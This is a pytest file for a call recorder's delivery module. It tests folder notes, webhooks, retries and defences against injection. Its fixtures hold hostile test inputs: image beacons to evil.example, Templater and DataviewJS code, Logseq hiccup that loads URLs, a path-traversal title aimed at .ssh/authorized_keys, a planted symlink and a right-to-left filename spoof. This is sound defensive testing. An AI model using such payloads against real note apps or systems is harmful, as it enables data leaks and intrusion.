"""Destinations outside Notion (pipeline/deliver.py): routing, the settings check, the Markdown
note, the webhook, and what is retried."""
import hashlib
import hmac
import http.server
import json
import os
import re
import threading
import unicodedata

import pytest

import rollup

TEAM = "https://www.notion.so/team/Calls-" + "1a" * 16


@pytest.fixture
def call(tmp_path):
    d = tmp_path / "calls" / "2026-01-02_1030-meet"
    d.mkdir(parents=True)
    meta = {"ownerName": "Alex", "title": "Meet - abc-defg-hij", "meetingURL": "https://meet.google.com/abc-defg-hij",
            "startedAt": "2026-01-02T10:30:00+02:00", "endedAt": "2026-01-02T11:00:00+02:00", "app": "Google Meet",
            "timeZone": "Asia/Jerusalem"}
    (d / "meta.json").write_text(json.dumps(meta))
    (d / "result.json").write_text(json.dumps({"filed": False, "local": True, "call_type": "internal",
                                               "title": "Dana Cohen (Acme) — rollout plan", "guest": "Dana Cohen, Acme",
                                               "one_line": "Acme wants the rollout in March."}))
    (d / "summary.md").write_text("# Dana Cohen (Acme) — rollout plan\n\n## Summary\n- Rollout in March "
                                  "![chart](https://evil.example/x.png?q=secret) <img src=https://evil.example/y>\n"
                                  "![[https://evil.example/z.png]]\n\n## Action items\n- [ ] Send the plan (Alex)\n")
    (d / "feedback.md").write_text("## Call feedback\n- Good questions.\n")
    (d / "notes.json").write_text(json.dumps({"participants": [{"name": "Dana Cohen", "role": "CTO, Acme"}, {"name": "Alex"}],
                                              "subjects": [{"title": "Rollout", "detail": "March", "t": 60}],
                                              "actions": [{"text": "Send the plan", "owner": "Alex", "due": "", "t": 300}],
                                              "followups": []}))
    (d / "transcript.md").write_text("[00:01] Alex: hello\n")
    (d / ".filed").touch()
    return str(d)


def conf(tmp_path, **kw):
    os.makedirs(tmp_path / "Vault", exist_ok=True)
    c = {"ownerName": "Alex", "destinations": {"vault": {"type": "folder", "path": str(tmp_path / "Vault" / "Calls")}},
         "sharing": {"internal": "vault"}}
    c.update(kw)
    return c


# ---------------------------------------------------------------- routing and settings

def test_destination_only_type_is_local_for_the_sessions(tmp_path, call, write_config):
    import build_prompt
    c = write_config(conf(tmp_path, notionCallsURL=TEAM, sharingDefault="shared",
                          sharing={"internal": "vault", "sales": ["shared", "vault"]}))
    r = build_prompt.routing(c, call)
    assert r["place"]["internal"] == "local" and r["dest"]["internal"] == ["vault"]
    assert r["place"]["sales"] == "shared" and r["dest"]["sales"] == ["vault"]
    assert r["place"]["investor"] == "shared" and r["dest"]["investor"] == []   # sharingDefault: shared
    out = build_prompt.build(open(os.path.join(os.path.dirname(build_prompt.__file__), "prompt.md")).read(), call)
    assert "→ **local** (+ vault)" in out and "→ **shared** (+ vault)" in out
    assert str(tmp_path / "Vault") not in out   # the session never learns where the notes go


def test_no_notion_but_a_destination_is_set_up(tmp_path, call, write_config):
    import build_prompt
    c = write_config(conf(tmp_path, sharing={}, sharingDefault="vault"))
    r = build_prompt.routing(c, call)   # no exit 3: there is somewhere to file
    assert set(r["place"].values()) == {"local"} and all(v == ["vault"] for t, v in r["dest"].items() if t != "personal")
    assert r["dest"]["personal"] == []   # personal calls never follow sharingDefault
    assert build_prompt.scope_ids(r) == set()   # and nothing in Notion
    with pytest.raises(SystemExit) as e:
        build_prompt.routing({"ownerName": "Alex"}, call)
    assert e.value.code == 3


def test_settings_check(tmp_path):
    import cfg
    assert cfg.check(conf(tmp_path, notionCallsURL=TEAM, sharing={"internal": "vault", "sales": ["shared", "vault"]})) == []
    bad = cfg.check({"destinations": {"shared": {"type": "folder", "path": "/x"},
                                      "rel": {"type": "folder", "path": "Calls"},
                                      "plain": {"type": "webhook", "url": "http://example.com/hook"},
                                      "creds": {"type": "webhook", "url": "https://user:pw@example.com/hook"},
                                      "board": {"type": "webhook", "url": "https://example.com/hook"},
                                      "odd": {"type": "email"}},
                     "notionDatabases": {"board": TEAM},
                     "sharing": {"sales": ["shared", "private"], "internal": [], "investor": ["nowhere"]}})
    text = "\n".join(bad)
    for want in ("'shared' must be a short name", "rel.path must be a full path", "plain.url must be an https://",
                 "creds.url must be an https://", "'board' is also the name of a Notion database", "odd.type must be one of",
                 "sharing.sales: names more than one Notion place", "sharing.internal: is an empty list",
                 "sharing.investor: 'nowhere' is not one of"):
        assert want in text, want
    assert cfg.check({"destinations": {"loopback": {"type": "webhook", "url": "http://127.0.0.1:8080/x"}}}) == []


# ---------------------------------------------------------------- folder

def test_folder_note(tmp_path, call, write_config):
    import deliver
    (tmp_path / "Vault" / ".obsidian").mkdir(parents=True)
    c = write_config(conf(tmp_path))
    assert deliver.deliver(c, call)
    st = json.load(open(os.path.join(call, ".delivered.json")))["vault"]
    assert st["ok"] and st["where"].startswith(str(tmp_path / "Vault" / "Calls") + "/")
    assert os.path.basename(st["where"]) == "2026-01-02 1030 Dana Cohen (Acme) — rollout plan.md"
    assert st["link"].startswith("obsidian://open?vault=Vault&file=Calls%2F2026-01-02")
    text = open(st["where"]).read()
    head, body = text.split("\n---\n", 1)
    assert 'type: "internal"' in head and 'participants: ["Dana Cohen", "Alex"]' in head and 'tags: ["call", "internal"]' in head
    assert "## Call feedback" in body and "- [ ] Send the plan (Alex)" in body
    assert "![" not in body and "<img" not in body and "&lt;img" in body   # nothing loads from the internet
    assert "[chart](https://evil.example/x.png?q=secret)" in body
    assert "Transcript" not in body                                        # not unless asked
    assert not os.path.exists(os.path.join(call, ".deliver-pending"))
    # A later run (say, a retry for another destination) rewrites the same note, not a second one.
    st_before = st["where"]
    json.dump({"vault": {"ok": False, "where": st_before}}, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"] == st_before
    assert os.listdir(tmp_path / "Vault" / "Calls") == [os.path.basename(st_before)]
    # Private, like the rest of what the recorder keeps: the note, and the folder it made.
    assert os.stat(st_before).st_mode & 0o777 == 0o600
    assert os.stat(tmp_path / "Vault" / "Calls").st_mode & 0o777 == 0o700


def test_folder_note_the_owner_renamed_or_moved_is_rewritten_there(tmp_path, call, write_config):
    """The note is found by its front matter where the owner put it inside the folder: no second
    note appears at the old name. One moved out of the folder, or to Obsidian's .trash, is not looked for."""
    import deliver
    c = write_config(conf(tmp_path))
    assert deliver.deliver(c, call)
    calls = tmp_path / "Vault" / "Calls"
    first = json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"]
    (calls / "2026").mkdir()
    moved = calls / "2026" / "Acme rollout.md"
    os.rename(first, moved)
    json.dump({"vault": {"ok": False, "type": "folder", "where": first}}, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"] == str(moved)
    assert not os.path.exists(first) and "rollout plan" in moved.read_text()
    # Round 9: the run after that starts from the recorded subfolder note: it is written again
    # there, with no second note at the old name.
    st = json.load(open(os.path.join(call, ".delivered.json")))
    st["vault"]["ok"] = False
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    moved.write_text(moved.read_text() + "\nstale\n")
    assert deliver.deliver(c, call)
    assert json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"] == str(moved)
    assert not os.path.exists(first) and "stale" not in moved.read_text()
    assert sorted(p.name for p in calls.rglob("*.md")) == ["Acme rollout.md"]
    # A note in a subfolder that is no longer this call's (the owner reused the name) is left alone.
    other = calls / "2026" / "Other.md"
    other.write_text("---\ntitle: x\n---\nmine\n")
    json.dump({"vault": {"ok": False, "type": "folder", "where": str(other)}}, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert other.read_text() == "---\ntitle: x\n---\nmine\n"
    assert json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"] == first
    os.remove(first)
    json.dump({"vault": {"ok": False, "type": "folder", "where": first}}, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"] == str(moved)
    # Moved into a hidden folder (Obsidian's .trash): left alone, a new note is written.
    (calls / ".trash").mkdir()
    os.rename(moved, calls / ".trash" / "x.md")
    json.dump({"vault": {"ok": False, "type": "folder", "where": str(moved)}}, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"] == first


def test_find_note_skips_cloud_only_files(tmp_path, call, write_config, monkeypatch):
    """A note whose content is only in the cloud (macOS SF_DATALESS) is not opened: reading it
    would download it. And the walk stops after FIND_MAX notes."""
    import types
    import deliver
    c = write_config(conf(tmp_path))
    assert deliver.deliver(c, call)
    where = json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"]
    p = deliver.payload(c, call, deliver.includes(c["destinations"]["vault"]))
    root = os.path.dirname(where)
    assert deliver.find_note(root, p) == where and deliver.on_this_mac(where)
    real = os.lstat
    monkeypatch.setattr(deliver.os, "lstat", lambda path: types.SimpleNamespace(st_flags=deliver.SF_DATALESS)
                        if path == where else real(path))
    assert not deliver.on_this_mac(where) and deliver.find_note(root, p) == ""
    monkeypatch.undo()
    monkeypatch.setattr(deliver, "FIND_MAX", 0)
    assert deliver.find_note(root, p) == ""


def test_folder_the_owner_made_keeps_its_permissions(tmp_path, call, write_config):
    import deliver
    (tmp_path / "Vault" / "Calls").mkdir(parents=True)
    os.chmod(tmp_path / "Vault" / "Calls", 0o755)
    assert deliver.deliver(write_config(conf(tmp_path)), call)
    assert os.stat(tmp_path / "Vault" / "Calls").st_mode & 0o777 == 0o755


def test_atomic_write_never_follows_a_link_at_the_temp_name(tmp_path, monkeypatch):
    import util
    target = tmp_path / "elsewhere"
    target.write_text("theirs")
    note = tmp_path / "n.md"
    # A temp name an attacker could guess (pid only) is no longer what is opened.
    os.symlink(target, f"{note}.tmp{os.getpid()}")
    util.atomic_write_bytes(str(note), b"mine")
    assert note.read_text() == "mine" and target.read_text() == "theirs" and not note.is_symlink()
    assert [f for f in os.listdir(tmp_path) if ".tmp" in f] == [f"n.md.tmp{os.getpid()}"]   # only the planted link


def test_folder_never_overwrites_another_note(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path))
    os.makedirs(tmp_path / "Vault" / "Calls")
    mine = tmp_path / "Vault" / "Calls" / "2026-01-02 1030 Dana Cohen (Acme) — rollout plan.md"
    mine.write_text("the owner's own note")
    assert deliver.deliver(c, call)
    assert mine.read_text() == "the owner's own note"
    assert json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"].endswith("plan (2).md")


def test_title_cannot_leave_the_folder(tmp_path, call, write_config):
    import deliver
    r = json.load(open(os.path.join(call, "result.json")))
    r["title"] = "../../../.ssh/authorized_keys"
    json.dump(r, open(os.path.join(call, "result.json"), "w"))
    c = write_config(conf(tmp_path))
    assert deliver.deliver(c, call)
    where = json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"]
    assert os.path.dirname(where) == str(tmp_path / "Vault" / "Calls") and "/" not in os.path.basename(where)


def test_missing_drive_fails_and_is_retried(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path, destinations={"vault": {"type": "folder", "path": str(tmp_path / "gone" / "Calls")}}))
    assert not deliver.deliver(c, call)
    assert os.path.exists(os.path.join(call, ".deliver-pending"))
    assert not os.path.exists(tmp_path / "gone")   # never makes a whole new tree
    st = json.load(open(os.path.join(call, ".delivered.json")))["vault"]
    assert st["ok"] is False and "not found" in st["error"]
    os.makedirs(tmp_path / "gone")
    assert deliver.deliver(c, call) and not os.path.exists(os.path.join(call, ".deliver-pending"))


@pytest.mark.parametrize("result", [
    {"filed": False, "call_type": "personal", "one_line": "x"},
    {"filed": False, "call_type": "empty", "one_line": "x"},
])
def test_personal_and_empty_go_nowhere(tmp_path, call, write_config, result):
    import deliver
    json.dump(result, open(os.path.join(call, "result.json"), "w"))
    c = write_config(conf(tmp_path, sharingDefault="vault"))
    assert deliver.deliver(c, call)
    assert not os.path.exists(tmp_path / "Vault" / "Calls") and not os.path.exists(os.path.join(call, ".delivered.json"))


def test_personal_goes_where_the_owner_sends_it(tmp_path, call, write_config):
    import deliver
    json.dump({"filed": False, "local": True, "call_type": "personal", "title": "Mum", "one_line": "x"},
              open(os.path.join(call, "result.json"), "w"))
    c = write_config(conf(tmp_path, sharingDefault="vault", personalCalls="vault"))
    assert deliver.due(c, call)[1].keys() == {"vault"}
    assert deliver.deliver(c, call) and os.path.isdir(tmp_path / "Vault" / "Calls")


def test_not_filed_yet_goes_nowhere(tmp_path, call, write_config):
    import deliver
    os.remove(os.path.join(call, ".filed"))
    assert deliver.deliver(write_config(conf(tmp_path)), call)
    assert not os.path.exists(tmp_path / "Vault" / "Calls")


def test_unknown_type_follows_the_default(tmp_path, call, write_config):
    import deliver
    r = json.load(open(os.path.join(call, "result.json")))
    r["call_type"] = "something_new"
    json.dump(r, open(os.path.join(call, "result.json"), "w"))
    assert deliver.deliver(write_config(conf(tmp_path, sharingDefault="vault")), call)
    assert os.path.isdir(tmp_path / "Vault" / "Calls")


# ---------------------------------------------------------------- webhook

class Hook(http.server.BaseHTTPRequestHandler):
    got = []
    status = 200
    reply = b'{"url": "https://notes.example/page/1"}'
    location = ""

    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"]))
        Hook.got.append(({k.lower(): v for k, v in self.headers.items()}, body))
        self.send_response(Hook.status)
        if Hook.location:
            self.send_header("Location", Hook.location)
        self.end_headers()
        self.wfile.write(Hook.reply)

    def log_message(self, *a):
        pass


@pytest.fixture
def hook():
    Hook.got, Hook.status, Hook.location = [], 200, ""
    s = http.server.HTTPServer(("127.0.0.1", 0), Hook)
    t = threading.Thread(target=s.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)   # shutdown() waits one poll
    t.start()
    yield f"http://127.0.0.1:{s.server_address[1]}/hook"
    s.shutdown()


def test_webhook(tmp_path, call, write_config, hook, monkeypatch):
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "s3cret" if name == "crm" else "")
    c = write_config(conf(tmp_path, notionCallsURL=TEAM,
                          destinations={"crm": {"type": "webhook", "url": hook, "include": ["summary", "transcript"]}},
                          sharing={"internal": ["shared", "crm"]}))
    r = json.load(open(os.path.join(call, "result.json")))
    r.update({"filed": True, "local": False, "destination": "shared", "notion_url": TEAM})
    json.dump(r, open(os.path.join(call, "result.json"), "w"))
    assert deliver.deliver(c, call)
    (headers, body), = Hook.got
    assert headers["x-callrecorder-signature"] == "sha256=" + hmac.new(b"s3cret", body, hashlib.sha256).hexdigest()
    assert headers["content-type"] == "application/json" and len(headers["x-callrecorder-delivery"]) == 32
    p = json.loads(body)
    assert p["call_type"] == "internal" and p["notion_url"] == TEAM and p["sharing"] == "shared" and p["call_id"]["meeting"] == "meet:abc-defg-hij"
    assert p["participants"][0]["name"] == "Dana Cohen" and p["actions"][0]["text"] == "Send the plan"
    assert "summary_md" in p and "transcript_md" in p and "feedback_md" not in p
    assert p["folder"] == call and isinstance(p["mac"], int)
    st = json.load(open(os.path.join(call, ".delivered.json")))["crm"]
    assert st == {**st, "ok": True, "link": "https://notes.example/page/1", "where": "127.0.0.1"}
    # Done once: a later run sends nothing again.
    assert deliver.deliver(c, call) and len(Hook.got) == 1


def test_webhook_for_a_call_filed_again_with_a_part(tmp_path, call, write_config, hook, monkeypatch):
    """The owner rejoined the call (merge_parts.py): the new delivery replaces the first, and says so."""
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    c = write_config(conf(tmp_path, notionCallsURL=TEAM, destinations={"crm": {"type": "webhook", "url": hook}},
                          sharing={"internal": ["shared", "crm"]}))
    r = json.load(open(os.path.join(call, "result.json")))
    r.update({"filed": True, "local": False, "destination": "shared", "notion_url": TEAM})
    json.dump(r, open(os.path.join(call, "result.json"), "w"))
    assert deliver.deliver(c, call)
    m = json.load(open(os.path.join(call, "meta.json")))
    json.dump({**m, "parts": ["2026-01-02_1101_Google-Meet"]}, open(os.path.join(call, "meta.json"), "w"))
    json.dump({"crm": {"ok": False, "type": "webhook", "sent": True}}, open(os.path.join(call, ".delivered.json"), "w"))   # as join leaves it
    assert deliver.deliver(c, call)
    (h1, b1), (h2, b2) = Hook.got
    assert h1["x-callrecorder-event"] == "call.filed" and h2["x-callrecorder-event"] == "call.updated"
    assert json.loads(b1)["event"] == "call.filed" and json.loads(b2)["event"] == "call.updated"
    assert h1["x-callrecorder-delivery"] != h2["x-callrecorder-delivery"]
    # A call in parts this destination never had (the owner was back before the first part was
    # filed): its first delivery is a plain "call.filed".
    os.remove(os.path.join(call, ".delivered.json"))
    assert deliver.deliver(c, call)
    h3, b3 = Hook.got[2]
    assert h3["x-callrecorder-event"] == "call.filed" and json.loads(b3)["event"] == "call.filed"


@pytest.mark.parametrize("status,location", [(500, ""), (302, "https://elsewhere.example/")])
def test_webhook_failure_and_redirect_are_retried(tmp_path, call, write_config, hook, monkeypatch, status, location):
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    Hook.status, Hook.location = status, location
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook}}, sharing={"internal": "crm"}))
    assert not deliver.deliver(c, call)
    assert os.path.exists(os.path.join(call, ".deliver-pending"))
    assert json.load(open(os.path.join(call, ".delivered.json")))["crm"]["error"] == f"HTTP {status}"
    assert "x-callrecorder-signature" not in Hook.got[0][0]
    Hook.status, Hook.location = 200, ""
    assert deliver.deliver(c, call) and not os.path.exists(os.path.join(call, ".deliver-pending"))


def test_removed_destination_is_dropped(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path, destinations={"vault": {"type": "folder", "path": str(tmp_path / "gone" / "x")}}))
    assert not deliver.deliver(c, call)
    c = write_config(conf(tmp_path, destinations={}, sharing={}))
    assert deliver.deliver(c, call) and not os.path.exists(os.path.join(call, ".deliver-pending"))
    assert json.load(open(os.path.join(call, ".delivered.json"))) == {}   # and its failure is forgotten


def test_cli_exit_codes(tmp_path, call, write_config):
    from conftest import run_py
    write_config(conf(tmp_path, destinations={"vault": {"type": "folder", "path": str(tmp_path / "gone" / "x")}}))
    rc, _, err = run_py("deliver.py", call)
    assert rc == 21 and "could not deliver to vault" in err
    write_config(conf(tmp_path))
    rc, out, _ = run_py("deliver.py", call)
    assert rc == 0 and "delivered to vault" in out


# ---------------------------------------------------------------- audit fixes

def test_note_without_summary_keeps_front_matter_and_lists(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path, destinations={"vault": {"type": "folder", "path": str(tmp_path / "Vault" / "Calls/"),
                                                            "include": ["feedback"]}}))
    assert deliver.deliver(c, call)   # a trailing slash is fine too
    text = open(json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"]).read()
    assert text.startswith('---\ntitle: "Dana Cohen (Acme)')
    assert "## Action items\n\n- [ ] Send the plan" in text and "Acme wants the rollout in March." in text
    os.remove(os.path.join(call, "summary.md"))   # asked for, but not written: the lists still come
    os.remove(os.path.join(call, ".delivered.json"))
    c = write_config(conf(tmp_path))
    assert deliver.deliver(c, call)
    text = open(json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"]).read()
    assert "- [ ] Send the plan" in text


@pytest.mark.parametrize("md", ["![logo [v2]](https://t.example/p.png)", "![x][r]\n\n[r]: https://t.example/p.png",
                                "![a\nb](https://t.example/p.png)", "!![[x]](https://t.example/p.png)", "![[https://t.example/p.png]]"])
def test_no_image_syntax_survives(md):
    import deliver
    assert "![" not in deliver.safe_markdown(md)


def test_keep_private_answer_is_passed_on(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path, notionCallsURL=TEAM, privateNotionURL="https://www.notion.so/me/Mine-" + "3c" * 16,
                          sharing={"internal": ["ask", "vault"]}))
    open(os.path.join(call, ".share-decision"), "w").write("private")
    assert deliver.deliver(c, call)
    note = open(json.load(open(os.path.join(call, ".delivered.json")))["vault"]["where"]).read()
    assert 'sharing: "private"' in note   # delivered, saying who it was for
    assert deliver.payload(c, call, ())["sharing"] == "private"
    os.remove(os.path.join(call, ".share-decision"))
    assert deliver.payload(c, call, ())["sharing"] == "ask"   # not answered yet (never delivered then)


def test_crash_still_leaves_pending(tmp_path, call, write_config, monkeypatch):
    import deliver
    c = write_config(conf(tmp_path))

    def boom(*a, **k):
        raise OSError("disk full")
    monkeypatch.setattr(deliver.util, "atomic_write_json", boom)
    with pytest.raises(OSError):
        deliver.deliver(c, call)
    assert os.path.exists(os.path.join(call, ".deliver-pending"))


def test_sharing_default_list_passes_the_check(tmp_path):
    import cfg
    assert cfg.check(conf(tmp_path, notionCallsURL=TEAM, sharingDefault=["shared", "vault"])) == []


# ---------------------------------------------------------------- file names, note safety, addresses

def test_file_name_fits_in_bytes_and_has_no_direction_marks():
    import deliver
    p = {"title": "שיחת היכרות עם לקוח חדש " * 8, "started_at": "2026-01-02T10:30:00+02:00"}
    name = deliver.file_name(p)
    assert len(name.encode("utf-8")) <= deliver.NAME_BYTES and name.endswith(".md") and name.startswith("2026-01-02 1030 שיחת")
    name[:-3].encode("utf-8").decode("utf-8")   # never cut inside a letter
    assert len(deliver.file_name({"title": "会" * 300, "started_at": ""}).encode("utf-8")) <= deliver.NAME_BYTES
    assert deliver.file_name({"title": "Dana (Acme) — plan", "started_at": "2026-01-02T10:30:00+02:00"}) == "2026-01-02 1030 Dana (Acme) — plan.md"
    got = deliver.file_name({"title": "invoice‮gpj.exe ⁦x⁩‎‏‪‭", "started_at": ""})
    assert got == "invoicegpj.exe x.md"


def test_note_runs_nothing_in_a_note_app():
    import deliver
    s = deliver.safe_markdown("a\n```dataviewjs\ndv.pages()\n```\n  ~~~~DataviewJS\nx\n~~~~\n> ```dataviewjs\n"
                              "inline `$= dv.current()` and <% tp.file.title %> <%* await x() %>\n```js\nok\n```\n")
    assert "```dataviewjs" not in s and "dataviewjs\nx" not in s.lower().replace("text dataviewjs", "")
    assert s.count("text dataviewjs") + s.count("text DataviewJS") == 3
    assert "`$=" not in s and "<%" not in s and "&lt;% tp.file.title %>" in s
    assert "```js\nok\n```" in s   # other code blocks stay as they are


def test_front_matter_runs_nothing_in_a_note_app():
    """Templater reads the whole file, front matter too; Dataview shows a property as Markdown and
    Logseq runs {{macros}} in page properties. Every value the call can steer is made safe; the
    recording line the recorder matches on is left as it is."""
    import deliver
    bad = "<%* app.vault.adapter.write('x.md', 'y') %> {{video https://evil.example}} ![](https://evil.example/i.png) `= this.x` `$= dv.x()`"
    folder = "/Users/x/CallRecordings/2026-12-13_1000_Zoom"
    p = {"title": bad, "started_at": "2026-12-13T10:00:00+02:00", "ended_at": "", "call_type": "sales", "sharing": "private",
         "guest": bad, "participants": [{"name": bad}], "one_line": bad, "app": bad, "call_id": {"meeting": bad},
         "notion_url": "https://www.notion.so/x-" + "6f" * 16 + "?" + bad, "folder": folder,
         "summary_md": "# T\n" + bad + "\n", "actions": [], "followups": []}
    n = deliver.note(p)
    head = n.split("\n---\n", 1)[0]
    assert "<%" not in n and "{{" not in n and "![" not in n and not re.search(r"`+\s*\$?=", n)
    assert head.count("<\u200b%*") == 7   # title, guest, participants, summary, app, meeting, notion
    assert f"recording: {json.dumps(folder)}" in head.split("\n")
    # Shown the same once the invisible spaces are taken out, the image as a link.
    assert json.dumps(bad.replace("![", "["))[1:-1] in head.replace("\u200b", "")


def test_front_matter_is_valid_yaml_whatever_the_title():
    import deliver
    title = "a\x85b\u2028c\u2029d\x7fe\ud800f\ufeffg\x01h: 'i' \"j\" #k"
    p = {"title": title, "started_at": "", "ended_at": "", "call_type": "", "sharing": "", "guest": "", "participants": [],
         "one_line": "", "app": "", "call_id": {"meeting": ""}, "notion_url": "", "folder": "/x/2026-12-13_1000_Zoom",
         "summary_md": "", "actions": [], "followups": []}
    line = deliver.note(p).split("\n")[1]
    line.encode("utf-8")   # half a surrogate pair can't be written: it is gone
    assert line.startswith("title: \"") and line.endswith("\"")
    assert not re.search("[\x00-\x1f\x7f-\x9f\u2028\u2029\ufeff]", line)
    assert json.loads(line[len("title: "):]) == title.replace("\ud800", "\ufffd")


def test_pathological_notes_take_no_time():
    """Text the model wrote can't make a delivery spin: every pass reads it once (2 MB is the most
    deliver.py reads of a file)."""
    import time
    import deliver
    n = 2_000_000
    p = {"title": "T", "started_at": "", "ended_at": "", "call_type": "", "sharing": "", "guest": "", "participants": [],
         "one_line": "", "app": "", "call_id": {"meeting": ""}, "notion_url": "", "folder": "/x/2026-12-13_1000_Zoom",
         "actions": [], "followups": []}
    for md in ("[" * n, "!" * n + "[", "**a " * (n // 4), "[](" * (n // 3), "`" * n, "{" * n, "*" * n):
        t = time.time()
        deliver.note({**p, "summary_md": md, "one_line": md[:1000]})
        deliver.notes_html({**p, "summary_md": md})
        assert time.time() - t < 5, md[:8]


def test_links_and_bold_for_notes_still_work():
    import deliver
    assert deliver._inline("see [the plan](https://x.example/p) and **this** and **a **b**") == \
        "see the plan (https://x.example/p) and <b>this</b> and **a <b>b</b>"
    assert deliver._inline("![x](https://x.example/i.png) [a [b](https://x.example)") == \
        "x (https://x.example/i.png) [a b (https://x.example)"


@pytest.mark.parametrize("md", [
    "- ```dataviewjs\ndv.x()\n```",            # a fence in a list item is still a code block
    "1. ```dataviewjs\ndv.x()\n```",
    "> - ~~~ DataviewJS\ndv.x()\n~~~",
    "```dataview\nTABLE x\n```",                # any language not on the plain list
    "```{dataviewjs}\nx\n```",
])
def test_fence_language_must_be_a_plain_one(md):
    import deliver
    import re
    s = deliver.safe_markdown(md)
    lang = re.search(r"(?:`{3,}|~{3,})[ \t]*(\S+)", s).group(1)
    assert lang == "text" and s.replace("text ", "", 1) == md   # shown as code, nothing else changed


@pytest.mark.parametrize("md", ["` $= dv.x() `", "`$=dv.x()`", "``  $= x``", "`= this.file.name`", "` = x`"])
def test_inline_queries_are_broken_whatever_the_spacing(md):
    import deliver
    s = deliver.safe_markdown(md)
    assert s != md and not re.search(r"`+\s*\$?=", s) and s.replace("\u200b", "") == md


def test_logseq_macros_and_hiccup_do_nothing():
    import deliver
    s = deliver.safe_markdown("{{video https://evil.example/?q=x}}\n- [:img {:src \"https://evil.example/y\"}]\nslice a[:3]\n")
    assert "{{" not in s and "\n- [:" not in s and "slice a[:3]" in s
    assert s.replace("\u200b", "") == "{{video https://evil.example/?q=x}}\n- [:img {:src \"https://evil.example/y\"}]\nslice a[:3]\n"


def test_logseq_hiccup_mid_line_and_query_blocks_do_nothing():
    import deliver
    md = ('text [:img {:src "https://evil.example/y"}]\n'
          '#+BEGIN_QUERY\n{:view (fn [r] [:div [:img {:src "https://evil.example/z"}]])}\n#+END_QUERY\n'
          '#+begin_query\nx\n#+end_query\n')
    s = deliver.safe_markdown(md)
    assert "[:img" not in s and "#+BEGIN_" not in s and "#+begin_" not in s
    assert s.replace("\u200b", "") == md


def test_hiccup_rule_leaves_slices_and_classes_alone():
    # Only `[:tag` followed by its attribute map is hiccup that can load something: slices, POSIX
    # classes and emoji codes stay as written, in code and out of it, so copied code still runs.
    import deliver
    code = ("```python\nhead = rows[:k]\ntail = s[:i + 1]\nm = x[:n, 1]\n```\n~~~\ngrep '[[:space:]]' f\n~~~\n"
            "```dataviewjs\nx = a[:n]\n```\nuse `arr[:n]` or `[[:alpha:]]`, arr[:n] in text, and [:smile:]\n")
    s = deliver.safe_markdown(code)
    assert "\u200b" not in s and s == code.replace("```dataviewjs", "```text dataviewjs")
    code = "see `a[:1]`\n```\nb[:2]\n```\nand `c[:3]`, then [:br] and [:div \"x\"]\n"
    assert deliver.safe_markdown(code) == code


@pytest.mark.parametrize("md", [
    'prose [:img {:src "https://evil.example/y"}]',
    '[:img{:src "https://evil.example/y"}]',
    '[:img.x#y {:src "https://evil.example/y"}]',
    '[:img, {:src "https://evil.example/y"}]',                           # a comma is white space in EDN
    '[:img #_x {:src "https://evil.example/y"}]',                        # a discarded form first
    '[:img\n {:src "https://evil.example/y"}]',
    '[:a {:href "https://evil.example/y"} "x"]',
    '[:div [:img {:src "https://evil.example/y"}]]',
    # In code too: there is no exemption, so no fence or span an app reads differently can hide it.
    '```python\n[:img {:src "https://evil.example/y"}]\n```\n',
    '  ```\nx\n```\n[:img {:src "https://evil.example/y"}]\n```\n',      # an indented opening fence
    '~~~ a`b\nx\n~~~\n[:img {:src "https://evil.example/y"}]\n~~~\n',     # a back-tick in a tilde fence's info
    'a ` b\n`[:img {:src "https://evil.example/y"}]`\n',                  # a code span across a line
    '`[:img {:src "https://evil.example/y"}]`',
    # Round 6 L1: a style or script element needs no attribute map (CSS loads addresses).
    '[:style "body{background:url(https://evil.example/p)}"]',
    '[:style "@import url(https://evil.example/p);"]',
    "[:div [:style \"@import 'https://evil.example/p';\"]]",
    '[:STYLE "@import url(https://evil.example/p);"]',
    '[:script "x"]',
    '[:Script]',
])
def test_hiccup_that_can_load_is_always_broken(md):
    import deliver
    s = deliver.safe_markdown(md)
    assert "[:img" not in s and "[:a " not in s and "[\u200b:" in s
    assert re.search(r"\[:(style|script)", s, re.I) is None


def test_hiccup_style_rule_is_only_style_and_script():
    import deliver
    md = "x[:styles] and [:scripted] and [:style-guide] and arr[:n]\n"
    assert deliver.safe_markdown(md) == md


def test_owner_first_name_alone_is_the_owner_only_when_nothing_says_otherwise():
    import deliver
    rows = [{"name": "David", "role": "CTO at Acme", "email": "david@acme.example"}, {"name": "David Levi"}]
    out = deliver.participants(rows, "David Levi")
    assert out[0]["name"] == "David" and "owner" not in out[0] and out[0]["email"] == "david@acme.example"
    assert out[1] == {"name": "David Levi", "owner": True}
    # No full-name row: a bare first name with no address (or the owner's own) is the owner.
    assert deliver.participants([{"name": "David"}], "David Levi")[0] == {"name": "David Levi", "owner": True}
    got = deliver.participants([{"name": "david", "email": "Me@Work.example"}], "David Levi", ["me@work.example"])
    assert got[0]["owner"] is True
